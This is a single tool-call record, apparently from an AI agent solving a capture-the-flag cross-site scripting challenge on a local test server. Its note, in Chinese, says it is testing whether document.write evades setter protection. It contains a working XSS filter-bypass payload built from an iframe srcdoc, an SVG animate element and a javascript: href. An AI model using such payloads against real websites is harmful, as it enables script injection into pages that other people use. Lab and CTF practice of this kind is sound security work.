# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试document.write避免setter保护

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, verify document.write bypasses Object.defineProperty setter in iframe srcdoc","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"flag","method":"POST","post-params":"solution=\u003ciframe srcdoc=\u0026lt;svg\u0026gt;\u0026lt;animate attributeName=href values=javascript:document.write(String.fromCharCode(88,83,83)) /\u0026gt;\u0026lt;a id=x\u0026gt;click\u0026lt;/a\u0026gt;\u0026lt;/svg\u0026gt;","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32785/xss25"},"human_readable_thought":"测试document.write避免setter保护","identifier":"test_document_write_xss","next_movements":[{"id":"test_pure_expression_xss","op":"doing"}]}
```

